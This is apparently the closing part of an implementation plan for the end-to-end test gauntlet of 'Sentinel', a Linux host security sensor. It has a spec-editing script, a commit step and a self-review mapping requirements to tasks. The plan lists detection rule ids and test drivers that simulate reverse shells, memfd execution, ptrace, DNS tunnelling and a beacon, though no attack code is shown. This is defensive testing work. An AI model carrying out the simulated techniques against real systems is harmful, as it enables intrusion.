text = text[:a] + pathlib.Path("build/s5-4-section14.md").read_text() + text[b:]
old_tree = "└─ tests/e2e/                    test_sentinel.py, gauntlet/ (scripts, payload sources, image builder)"
new_tree = "└─ tests/e2e/                    test_sentinel.py, rows.py, hostnet.py, assets.py, gauntlet/ (src/: static helpers, drivers/: guest drivers)"
assert text.count(old_tree) == 1
text = text.replace(old_tree, new_tree)
spec.write_text(text.rstrip("\n") + "\n\n" + pathlib.Path("build/s5-4-section17.md").read_text())
PY
```

and `rm build/s5-4-section14.md build/s5-4-section17.md`.

Run: `grep -n 'Sliver' docs/superpowers/specs/2026-11-12-sentinel-core-design.md`
Expected: only lines outside §14 (the §1/§2 goals text) and the new "replaces the Sliver implant" sentences; no `make tools` fetch line.

- [x] **Step 8: Check and commit**

Run: `make check`
Expected: PASS (documentation only).

```bash
git add docs/superpowers/specs/2026-12-02-sentinel-s5-design.md docs/superpowers/specs/2026-11-12-sentinel-core-design.md
git commit -F - <<'MSG'
docs(sentinel): S5 §4.5 notes and limits, §14's gauntlet as built, §17.11 S5 outcomes

The gauntlet's 24 rows and the Base ISO suite's 9 steps pass on the installed
ISO; the measured idle budget is recorded. §14's table loses the Sliver row and
its fetch and man, and gains the S5 rows, the virtio keyboard and QMP.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---
## Self-review

### Spec coverage

| s4-v2 item | What it requires | Task(s) |
|---|---|---|
| 4.0 | `aios_sentinel.slice` gets `RefuseManualStop=yes`, the unit keeps its own; a gauntlet row asserts it | 1 (slice, bats), 15 (`REFUSALS`: `systemctl stop the slice`), 21 (`test_400`); the dependency-stop route is open question 12b and a §4.5 limit (26) |
| 4.1 own suite, own install | `tests/e2e/test_sentinel.py`, its own module fixture, a fresh unattended install with the base suite's installer path; rows in one boot, then the reboot rows | 2 (pass and failure counting for a non-incremental module), 3 (`gauntlet_config`, `build/e2e/gauntlet/`), 5 (`install_from_iso`), 17 (`g` fixture) |
| 4.1 make targets | `make e2e` = base then gauntlet; `make e2e-gauntlet` = gauntlet only | 12 (`--check-tools`), 16 |
| 4.1 assets | read-only CD-ROM (xorriso): static C helpers built on the host, the simulated beacon, guest drivers | 7, 8 (helpers, beacon), 9–11 (drivers), 12 (image), 3 (the CD on boots from the disk), 17 (`mount_assets`) |
| 4.1 QEMU | `-device virtio-keyboard-pci`; a QMP socket | 3, 4 (`Qmp.send_key`); used by 19 (`test_209`) and 23 (`test_600`) |
| 4.1 host side | accept-counting TCP listeners; a DNS stub on a free port, never 5353, NXDOMAIN, `resolvectl dns <link> 10.0.2.2:<port>` + `~.`; the stub saw the queries | 6, 13 (`dns_setup`), 19 (`test_212`) |
| 4.1 user context | user rows in the user's own slice via `systemd-run --user --scope`; one row deliberately a `system.slice` service | 13 (`user_cmd`), 17 (quiet-start check), 18 (`test_206` scope origin, no deadline), 20 (`test_305`, `test_306`) |
| 4.2 cursor and match | hash of the last alert; poll, settle, nothing else carries the token; rule id and pid or argv token | 9 (`alerts.py`), 14 (`Cursor`, `Row.carries`, `Expect`, `AlertWatch`), 17 (`begin`, `alerts_after`) |
| 4.2 effect | denied: errno, no marker; would-deny: marker; freeze: `cgroup.freeze` 1, `release` thaws, `kill` empties | 13 (`assert_refused`, `assert_ran`), 17 (`assert_frozen`, `assert_released`, `assert_killed`), 18–21 |
| 4.2 global invariants | after every row until SysRq: `NRestarts=0`, MainPID and start time unchanged, no `unclean-restart`/`sensor-overflow`/`lockdown-gap` since the start | 2 (teardown failures count), 14 (`Invariants`, `invariant_problems`), 17 (`capture_invariants`, `row_guard`), 23 (ends them) |
| 4.2 lockdown probes | exec of a `/usr` binary's copy from a writable path and a connect to the host, positive control first, exact errno after | 10 (`sysrq_probe.py`, `shutdown_probe.py`), 15 (`sysrq_problems`, `shutdown_problems`), 23, 25 |
| 4.2 failure dump | `sentinel alerts --json`, `sentinel status`, the journal since the row's cursor | 14 (journal cursor), 15 (`dump_commands`, `render_dump`, `resync`), 2 (`rep_call`), 17 (`row_guard`, `recover_and_dump`) |
| 4.2 storm brake | ≤ 4 automatic actions in any minute | 15 (`StormBrake`), 17 (`freeze_user_shell`, `freeze_system_service`) |
| 4.3.1 quiet start | boot-id filtered; Secure Boot `enabled (user)`, lockdown `[integrity]`; zero medium+; benign workload adds none; beacon starts | 9 (`since-boot`), 17 (`test_100`, `start_beacon`); amendment 7 (boot = `btime`) |
| 4.3.2 detection rows | memfd, `/dev/shm`, `/tmp`, `/var/tmp`, deleted; reverse shell frozen/released/killed; `ld-preload`/`LD_AUDIT` short-lived; ptrace; input + `uinput`; user listener; `persistence-write` via symlink; DNS tunnel; beacon last (≥ 6 accepts) | 18 (201–206), 19 (207–213) |
| 4.3.3 S5a re-checks | nested subvolume under `/var/tmp`; `/dev/shm` in `unshare -Urm`; PrivateTmp exec from `/usr` during the lockdown; module sources; frozen `system.slice` service at `service_freeze_timeout`; tighten now / loosen after reboot | 20 (301–306), 23 (the PrivateTmp/ProtectSystem probe, amendment 8) |
| 4.3.4 refusal sweep | one table-driven test, each case refused with its alert, the daemon untouched — the 22 listed cases | 15 (`REFUSALS`), 21 (`test_400`) |
| 4.3.5 budget | after the beacon stops: idle CPU < 1 % over 60 s, RSS ≤ 64 MiB | 10 (`budget.py`), 15 (`budget_problems`), 22 (`test_500`) |
| 4.3.6 SysRq-i | `/run` drop-in `RestartSec=20`; `kernel.sysrq=64`; QMP `send-key alt-sysrq-i`; probe `Restart=always`, `RestartSec=0`, reads its kill time, probes at ~7 s; `unclean-restart` and `lockdown-gap` with both counts; restart from the snapshot; `sentinel verify`; re-login; invariants end | 4, 10, 15, 17 (`install_restart_dropin`, `relogin`), 23 (`test_600`) |
| 4.3.7 clean reboot | `DefaultDependencies=no` probe ignoring SIGTERM, holding `/dev/ttyS0`; ~1 s allowed, ~7 s EPERM; no stall; no exitrd; expected generation, Sentinel `ok`; no medium+ of the shutdown | 10, 15, 24 (open question 12a), 25 (`test_700`); amendment 7 (the shutdown's window) |
| 4.4 spec updates | §14 table: the simulated beacon replaces Sliver and its fetch, no `man`, keyboard and QMP explicit, new rows; §17 S5 amendments | 26 (§14, §15, §17.11, §4.5) |

Rows that need another row: `test_213` checks the beacon `test_100` started; `test_500` stops the beacon itself if `test_213` did not; `test_600` and `test_700` run last because they kill everything and reboot. Every other row is self-contained.

### Placeholder scan

No "TBD", "TODO", "similar to Task N" or "add error handling". The one value the plan cannot know is the measured budget (Task 26 Step 6): the step prints it with a command and says where it goes. Test counts in Expected lines assume xorriso on the host; Task 12 states the one-skip variant. Open questions 12a–12d each name the default the tasks implement.

### Type and name consistency

- `vm.py`: `VmConfig.gauntlet`, `VmConfig.qmp_socket`, `qemu_argv(cfg, *, install, assets=None)`, `gauntlet_config(base)`, `Vm(cfg, assets=None)` (3); `Qmp`, `QmpError`, `Vm.qmp()` (4). Used by `test_sentinel.py` (17, 23).
- `test_e2e.py`: `NETWORK_FAILURE`, `INSTALL_ATTEMPTS`, `is_network_failure`, `run_install`, `install_from_iso` (5); used by `test_01` and the `g` fixture (17).
- `conftest.py`: `rep_<when>`, `_aios_passed` for every test, `_aios_any_failed` (2); read by `row_guard` and `g` (17).
- `hostnet.py`: `AcceptCounter(hold, host)` (`port`, `accepted`, `close`), `parse_question`, `nxdomain_reply`, `DnsStub(host)` (`port`, `names`, `count_under`, `close`), `HostNet()` (`beacon`, `probe`, `shutdown`, `shells`, `dns`) (6); used in 8, 10, 11 (unit tests) and 17, 19, 22, 23, 25.
- `assets.py`: `GAUNTLET_DIR`, `SRC_DIR`, `DRIVERS_DIR`, `CFLAGS`, `helper_names`, `compile_helper`, `is_static_elf` (7); `VOLUME`, `sha256sums`, `stage`, `build_iso`, `build_assets`, `static_link_works`, `tool_problems`, `--check-tools` (12). Used by 16 (Makefile) and 17.
- Helpers: `marker`, `try_exec`, `memfd_exec`, `tmpfile_exec` (7); `open_dev`, `listen_any`, `try_write` (`create`, `open`, `write`), `ptrace_attach`, `bpf_tamper` (`map-ids`, `obj-get`, `prog-kprobe`), `beacon` (8). Their refused steps in `assert_refused` and `REFUSALS`: `exec` (201, 202, 205, 302), `open` (211 with EROFS; the sweep's writes), `write` (the move), `attach`, `obj-get`, `prog-load`.
- Drivers: `alerts.py` (`cursor` → `{"hash", "ts"}`; `after HASH TS [--rule]`; `since-boot [--min]`; `window FROM TO [--min]`) (9); `sysrq_probe.py` (`--dir --host --port --probe-at --console --beats --once`; state `{"controls": {copy, usr, connect}}`; result `restarted_after probe_at copy usr connect controls`), `shutdown_probe.py` (`--dir --host --port --tty --early --late --exitrd`; line `{"early": {at, copy, connect}, "late": {…}, "exitrd"}`), `budget.py` (`reader_pid pid0 pid1 cgroup usage_usec0 usage_usec1 wall_s rss_kib rss_anon_kib rss_file_kib rss_shmem_kib`) (10); `beacon_report.py`, `dns_burst.py`, `devices.py`, `autoload.py`, `as_pid.sh`, `revshell_bash.sh`, `revshell_py.sh` (11). `rows.sysrq_problems`, `shutdown_problems` and `budget_problems` (15) read exactly those keys.
- `rows.py`: constants, `token`, `helper`, `driver`, `sh`, `user_cmd`, `system_unit_cmd(…, slice_=…)`, `unit_prop_cmd`, `props_cmd`, `parse_props`, `stop_unit_cmd(*units, user=)`, `HelperResult`, `parse_helper`, `assert_refused`, `assert_ran`, `map_refusals`, `wait_until`, `dns_setup`, `dns_teardown` (13); `Cursor(alert, ts, journal)`, `CURSOR_CMD`, `parse_cursor`, `parse_alerts`, `alert_seconds`, `summarize`, `Row`, `Expect`, `missing`, `found`, `unexpected`, `AlertWatch(fetch: Cursor → alerts)`, `Frozen`, `INVARIANT_PROPS`, `FORBIDDEN_RULES`, `Invariants(main_pid, start, cursor)`, `invariant_problems` (14); `StormBrake`, `BUDGET_*`, `cpu_percent`, `budget_problems`, `sysrq_problems`, `shutdown_problems`, `gap_in`, `since_beat_in`, `beacon_problems`, `Refusal(name, kind, argv, guard, step, output, setup, cleanup)`, `REFUSALS`, `fill`, `dump_commands`, `render_dump`, `resync` (15).
- `test_sentinel.py`: `Gauntlet` (`machine net brake watch row beacon invariants`; `boot mount_assets relogin begin alerts_after assert_quiet user user_check run_helper run_as_pid install_marker main_pid wait_main_pid daemon_props daemon_pid assert_daemon_unchanged capture_invariants invariant_problems install_restart_dropin start_beacon stop_beacon freeze_user_shell freeze_system_service assert_frozen assert_released assert_killed assert_unit_ended await_expiry recover_and_dump`), `Beacon`, fixtures `net`, `g`, `row_guard` (17); `LIVE_CONFIG_EDIT`, `LATER_LINE`, `NOW_LINE` (20); `refuse` (21); `SHUTDOWN_STALL` (25); the 24 tests of `GAUNTLET_ROWS` (17–25).
- Alert rule ids the rows expect, as the contract quotes them: `exec-memfd exec-shm exec-tmp exec-deleted reverse-shell ld-preload ptrace-other input-read uinput-open user-listener persistence-write dns-tunnel beacon module-autoload-user quarantine-expired config-changed self-guard (guard: signal cgroup oom-adj ptrace bpf-fd bpf-load umount file) unclean-restart lockdown-gap`; forbidden by the invariants `unclean-restart sensor-overflow lockdown-gap`; absent `module-load restart-snapshot-missing restart-config-ignored`.

### Risks the run may expose (and where each surfaces)

- **The quiet start is the first time anything asserts zero medium+ alerts on an installed boot.** The base suite never did. A `module-autoload-user` from the user's login session, an `input-read` from something opening the new virtio keyboard at boot, or a `module-load` from a memory load would fail `test_100` with the alerts listed — a finding for the controller, not a harness bug.
- **SysRq-i re-login, shutdown-probe timing, the RSS budget** — binding amendment 11.
- **Open questions 12a–12d** — each default is implemented; a different decision changes Tasks 1 (b), 3 (c), 17/18 (d) or 24/25 (a).
- **`systemd-run --user --machine=tester@` from the run0 shell** relies on systemd 262's local user-bus transport (`-M user@.host`); the quiet start's scope check fails first, with the line's output, if it does not hold.
- **The refusal sweep's exact refusal points** (the move refused at the write, `oom_score_adj` at the open, `umount`'s message) come from §1's VM scenarios on a virtme-ng kernel; the installed kernel is the same series. A case that differs fails with its own message and the others still run.
- **`kmod` loads `/usr` modules with `finit_module`** (in-kernel decompression), which `test_304` and the quiet start assume: a kmod that decompressed in user space and called `init_module` would make every load a memory load, which §3.5 alerts on.
- **The reverse shells released in `test_206` must exit on their own**: they rely on §6's socket destruction at the freeze. A shell that kept reading a live socket would hold its unit past the row's 20 s bound.
